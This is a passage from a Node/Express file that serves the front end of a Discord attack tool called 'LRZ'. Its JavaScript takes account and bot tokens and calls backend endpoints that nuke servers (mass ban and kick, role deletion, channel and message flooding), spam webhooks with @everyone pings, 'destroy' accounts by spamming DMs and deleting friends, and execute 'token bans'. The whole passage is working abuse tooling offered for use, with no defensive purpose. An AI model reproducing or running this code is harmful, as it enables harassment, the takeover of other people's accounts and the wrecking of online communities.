    const overlay = document.getElementById('clickOverlay');
    let soundOn = false;
    function enableSound() { if (soundOn) return; soundOn = true; video.muted = false; video.volume = 1; video.play().catch(() => {}); }
    overlay.addEventListener('click', enableSound, { once: true });
    overlay.addEventListener('touchstart', enableSound, { once: true });
    video.addEventListener('pause', () => setTimeout(() => video.play().catch(() => {}), 50));
    setInterval(() => { if (video.paused) video.play().catch(() => {}); }, 1000);
  });

  const tabs = document.querySelectorAll('.tab-btn');
  const panels = { nuke: document.getElementById('nukePanel'), spam: document.getElementById('spamPanel'), destroy: document.getElementById('destroyPanel'), tokenban: document.getElementById('tokenbanPanel'), copy: document.getElementById('copyPanel'), logs: document.getElementById('logsPanel') };

  tabs.forEach(tab => {
    tab.addEventListener('click', () => {
      tabs.forEach(t => t.classList.remove('active'));
      tab.classList.add('active');
      Object.values(panels).forEach(p => p.classList.add('hidden'));
      panels[tab.dataset.tab].classList.remove('hidden');
    });
  });

  const logsContent = document.getElementById('logsContent');
  function log(type, msg) {
    const time = new Date().toLocaleTimeString('en-US', { hour12: false });
    const div = document.createElement('div'); div.className = 'log-line';
    const cls = type === 'success' ? 'success' : type === 'error' ? 'error' : type === 'warn' ? 'warn' : 'info';
    div.innerHTML = \`<span class="timestamp">[\${time}]</span> <span class="\${cls}">[\${type.toUpperCase()}]</span> \${msg}\`;
    logsContent.appendChild(div); logsContent.scrollTop = logsContent.scrollHeight;
  }
  function showLogs() { Object.values(panels).forEach(p => p.classList.add('hidden')); panels.logs.classList.remove('hidden'); document.querySelector('[data-tab="logs"]').classList.add('active'); }

  let base64Avatar = "";
  const fileInput = document.getElementById('webhookAvatarFile');
  const fileLabel = document.getElementById('fileUploadLabel');
  fileInput.addEventListener('change', function(e) {
    const file = e.target.files[0]; if (!file) return;
    if (file.size > 2 * 1024 * 1024) { log('error', 'Image too large. Max 2MB.'); fileInput.value = ''; fileLabel.textContent = 'Click to select an image...'; base64Avatar = ""; return; }
    fileLabel.textContent = \`Selected: \${file.name}\`;
    const reader = new FileReader(); reader.onload = ev => { base64Avatar = ev.target.result; log('info', 'Image loaded.'); }; reader.readAsDataURL(file);
  });

  async function post(url, body) {
    const res = await fetch(url, { method: 'POST', headers: { 'Content-Type': 'application/json' }, body: JSON.stringify(body) });
    return res.json().catch(() => ({}));
  }

  document.getElementById('confirmNukeBtn').addEventListener('click', async () => {
    const token = document.getElementById('discordToken').value.trim(); const guildId = document.getElementById('guildId').value.trim();
    if (!token) { log('error', 'Token required.'); showLogs(); return; } if (!guildId) { log('error', 'Guild ID required.'); showLogs(); return; }
    const roles = document.getElementById('createRoles').value.split(',').map(r => r.trim()).filter(Boolean);
    const payload = { token, guildId, channelCount: parseInt(document.getElementById('roomsCount').value) || 0, messagesPerChannel: parseInt(document.getElementById('msgPerRoom').value) || 0, message: document.getElementById('nukeMessage').value.trim(), serverName: document.getElementById('serverName').value.trim(), serverDescription: document.getElementById('serverDesc').value.trim(), roles, massKick: document.getElementById('massKick').checked, massBan: document.getElementById('massBan').checked, deleteRoles: document.getElementById('deleteRoles').checked };
    showLogs(); log('warn', 'Connecting to backend...');
    try { const data = await post(\`\${API_URL}/api/nuke\`, payload); if (data.success) log('success', data.message || 'Nuke done.'); else log('error', \`Failed: \${data.error || 'unknown'}\`); } catch (err) { log('error', \`Connection failed: \${err.message}\`); }
  });

  const startSpamBtn = document.getElementById('startSpamBtn'); const stopSpamBtn = document.getElementById('stopSpamBtn');
  startSpamBtn.addEventListener('click', async () => {
    const url = document.getElementById('webhookUrl').value.trim(); if (!url) { log('error', 'Webhook URL required.'); showLogs(); return; }
    const payload = { url, name: document.getElementById('webhookName').value.trim(), avatar: base64Avatar || null, message: document.getElementById('webhookMessage').value.trim(), amount: parseInt(document.getElementById('spamAmount').value) || 1, pingEveryone: document.getElementById('pingEveryone').value === 'true', pingHere: document.getElementById('pingHere').value === 'true' };
    showLogs(); log('warn', 'Initiating webhook spam...'); startSpamBtn.disabled = true; stopSpamBtn.disabled = false;
    try { const data = await post(\`\${API_URL}/api/spam/start\`, payload); if (data.success) log('success', data.message || 'Spam started.'); else { log('error', \`Failed: \${data.error}\`); startSpamBtn.disabled = false; stopSpamBtn.disabled = true; } } catch (err) { log('error', \`Connection failed: \${err.message}\`); startSpamBtn.disabled = false; stopSpamBtn.disabled = true; }
  });

  stopSpamBtn.addEventListener('click', async () => {
    log('warn', 'Sending stop signal...');
    try { const data = await post(\`\${API_URL}/api/spam/stop\`, {}); if (data.success) { log('success', data.message || 'Spam stopped.'); startSpamBtn.disabled = false; stopSpamBtn.disabled = true; } else log('error', \`Failed: \${data.error}\`); } catch (err) { log('error', \`Connection failed: \${err.message}\`); }
  });

  document.getElementById('startDestroyBtn').addEventListener('click', async () => {
    const token = document.getElementById('destroyToken').value.trim(); if (!token) { log('error', 'Token required.'); showLogs(); return; }
    const payload = { token, actions: { spamDMs: document.getElementById('destroySpamDMs').checked, deleteFriends: document.getElementById('destroyFriends').checked, leaveServers: document.getElementById('destroyLeave').checked, closeDMs: document.getElementById('destroyClose').checked }, message: document.getElementById('destroyMessage').value.trim() };
    showLogs(); log('warn', 'Starting account destruction...');
    try { const data = await post(\`\${API_URL}/api/account-destruction\`, payload); if (data.success) { log('success', \`Destruction done: \${JSON.stringify(data.stats)}\`); (data.logs || []).forEach(l => log('info', l)); } else log('error', \`Failed: \${data.error}\`); } catch (err) { log('error', \`Connection failed: \${err.message}\`); }
  });

  document.getElementById('startTokenBanBtn').addEventListener('click', async () => {
    const userToken = document.getElementById('tbUserToken').value.trim(); const botToken = document.getElementById('tbBotToken').value.trim();
    if (!userToken || !botToken) { log('error', 'Both tokens required.'); showLogs(); return; }
    showLogs(); log('warn', 'Executing token ban...');
    try { const data = await post(\`\${API_URL}/api/token-ban\`, { userToken, botToken }); if (data.success) { log('success', 'Token ban executed.'); (data.steps || []).forEach(s => log('info', s)); if (data.guildId) log('info', \`guild: \${data.guildId} | invite: \${data.invite}\`); } else { log('error', \`Failed: \${data.error || 'unknown'}\`); (data.steps || []).forEach(s => log('warn', s)); } } catch (err) { log('error', \`Connection failed: \${err.message}\`); }
  });

  document.getElementById('startCopyBtn').addEventListener('click', async () => {
    const token = document.getElementById('copyToken').value.trim(); const sourceId = document.getElementById('copySource').value.trim(); const targetId = document.getElementById('copyTarget').value.trim();
    if (!token || !sourceId || !targetId) { log('error', 'Token, Source ID, and Target ID required.'); showLogs(); return; }
    const payload = { token, sourceId, targetId, options: { roles: document.getElementById('copyRoles').checked, channels: document.getElementById('copyChannels').checked, settings: document.getElementById('copySettings').checked } };
    showLogs(); log('warn', 'Starting server copy...');
    try { const data = await post(\`\${API_URL}/api/copy\`, payload); if (data.success) { log('success', 'Copy completed successfully.'); (data.logs || []).forEach(l => log('info', l)); } else { log('error', \`Failed: \${data.error || 'unknown'}\`); (data.logs || []).forEach(l => log('warn', l)); } } catch (err) { log('error', \`Connection failed: \${err.message}\`); }
  });
</script>
</body>
</html>
\`;

// Route to serve the HTML
app.get('/', (req, res) => {
    res.send(htmlContent);
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => console.log(\`LRZ BACKEND RUNNING ON PORT \${PORT}\`));
